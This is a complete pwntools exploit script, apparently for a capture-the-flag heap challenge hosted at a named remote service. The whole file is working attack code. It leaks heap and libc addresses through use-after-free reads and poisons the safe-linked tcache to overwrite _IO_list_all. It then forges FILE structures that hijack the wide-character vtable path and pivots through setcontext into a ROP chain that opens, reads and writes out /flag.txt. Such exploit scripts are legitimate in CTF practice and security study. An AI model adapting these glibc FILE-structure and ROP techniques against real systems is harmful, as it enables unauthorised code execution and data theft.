#!/usr/bin/env python3

from pwn import *

context.terminal = ["foot", "-e", "sh", "-c"]

exe = ELF('chal_patched', checksec=False)
libc = ELF('libc.so.6', checksec=False)
context.binary = exe

info = log.info

s    = lambda data, proc=None, **kw: (proc or p).send(data, **kw)
sa   = lambda delim, data=b"", proc=None, **kw: (proc or p).sendafter(delim, data, **kw)
sl   = lambda data=b"", proc=None, **kw: (proc or p).sendline(data, **kw)
sla  = lambda delim, data=b"", proc=None, **kw: (proc or p).sendlineafter(delim, data, **kw)
sn   = lambda num, proc=None, **kw: (proc or p).send(str(num).encode(), **kw)
sna  = lambda delim, num, proc=None, **kw: (proc or p).sendafter(delim, str(num).encode(), **kw)
sln  = lambda num, proc=None, **kw: (proc or p).sendline(str(num).encode(), **kw)
slna = lambda delim, num, proc=None, **kw: (proc or p).sendlineafter(delim, str(num).encode(), **kw)
ru   = lambda delim, proc=None, **kw: (proc or p).recvuntil(delim, **kw)
rl   = lambda proc=None, **kw: (proc or p).recvline(**kw)
r    = lambda numb=4096, proc=None, **kw: (proc or p).recv(numb, **kw)


def GDB():
    if not args.REMOTE:
        gdb.attach(p, gdbscript='''
        b*_IO_wdoallocbuf+36
        b*_IO_wfile_overflow
        c
        ''')
        sleep(1)

# nc byteshyftstudios.com 1337
if args.REMOTE:
    p = remote('byteshyftstudios.com', 1337)
else:
    p = process([exe.path])
GDB()

def add(slot, span, body = b''):
    sla(b'  : ', b'1')
    slna(b'slot: ', slot)
    slna(b'span: ', span)
    sa(b'body: ', body.ljust(span, b' '))

def edit(slot, body = b''):
    sla(b'  : ', b'2')
    slna(b'slot: ', slot)
    sa(b'body: ', body)

def recall(slot):
    sla(b'  : ', b'3')
    slna(b'slot: ', slot)

def retire(slot):
    sla(b'  : ', b'4')
    slna(b'slot: ', slot)

def fake_sl(victim, target):
    return (victim>>12) ^ target




add(0, 0x100, b'a'*0x100)
add(2, 0x450, b'c'*0x450)

add(1, 0x100, b'b'*0x100)

add(5, 0x400, b'5'*0x400)

retire(0)
recall(0)

heap_base = u64(r(8)) << 12
info(f'heap base: {hex(heap_base)}')

retire(1)


retire(2)
recall(2)

libc_leak = u64(r(8))
libc.address = libc_leak - 0x210b20
info(f'libc leak: {hex(libc_leak)}')
info(f'libc base: {hex(libc.address)}')

target = libc.sym.__GI__IO_list_all
victim = heap_base +0x910
res  = fake_sl(victim, target)

edit(1, p64(res).ljust(0x100, b'\0'))


add(3, 0x100, b'pad'.ljust(0x100, b'\0'))

fake_stderr = FileStructure()
fake_stderr.flags = 0x3b01010101010101
fake_stderr._IO_read_ptr = b'hihi'
fake_stderr._IO_write_ptr = heap_base+0x5000
fake_stderr._IO_write_base = 0
fake_stderr.chain = libc.sym._IO_list_all
fake_stderr.vtable = libc.sym._IO_wfile_jumps
fake_stderr._lock = libc.sym._IO_stdfile_2_lock
fake_stderr._wide_data = heap_base +0xb10 -0xe0# check later

fake_IO_list_all = flat(
    heap_base +0x920
).ljust(0x20, b'\0') 
fake_IO_list_all += bytes(fake_stderr)

# overwrite _IO_list_all
add(4, 0x100,  fake_IO_list_all.ljust(0x100, b'\0'))


io = FileStructure()
io.flags = 0x3b01010101010101
io._IO_read_ptr = b'%10$p'
io._IO_write_ptr = heap_base+0x5000
io._IO_write_base = 0
io.chain = libc.sym._IO_2_1_stderr_
io.vtable = libc.sym._IO_wfile_jumps
io._lock = heap_base+0xb20
io._wide_data = heap_base +0xa00 -0xe0# check later


pop_rdi = 0x0000000000119e9c + libc.address
pop_rsi = 0x000000000011b07d + libc.address
pop_rdx = 0x00000000000bbbfc + libc.address # 0x00000000000bbbfc : pop rdx ; xor eax, eax ; pop rbx ; pop r12 ; pop r13 ; pop rbp ; ret
pop_rax = 0x00000000000e4e97 + libc.address
syscall = 0x125d34 + libc.address

load = bytes(io) 
load += flat(
    heap_base+0xa08-0x68,
    libc.sym.printf,
    b'\0'*0x100,
    heap_base+0xb18-0x68,
    libc.sym.setcontext+61,
)

ropchain = flat(
    b'\0'*0xa0,
    heap_base+0xbd0,
    # open
    pop_rdi,
    heap_base+0xcc0, 
    pop_rsi,
    0,
    pop_rdx,
    0,
    0, 0, 0, 0,
    pop_rax,
    2,
    syscall,

    # read
    pop_rdi, 3, 
    pop_rsi,
    heap_base+0xcd0,
    pop_rdx,
    0x50,
    0, 0, 0, 0,
    pop_rax,
    0,
    syscall,

    # write
    pop_rdi, 1, 
    pop_rax, 1,
    syscall,
    b'/flag.txt\0'
)

load += ropchain

edit(5, load.ljust(0x400, b'\0'))

slna(b': ', 5)
p.interactive()
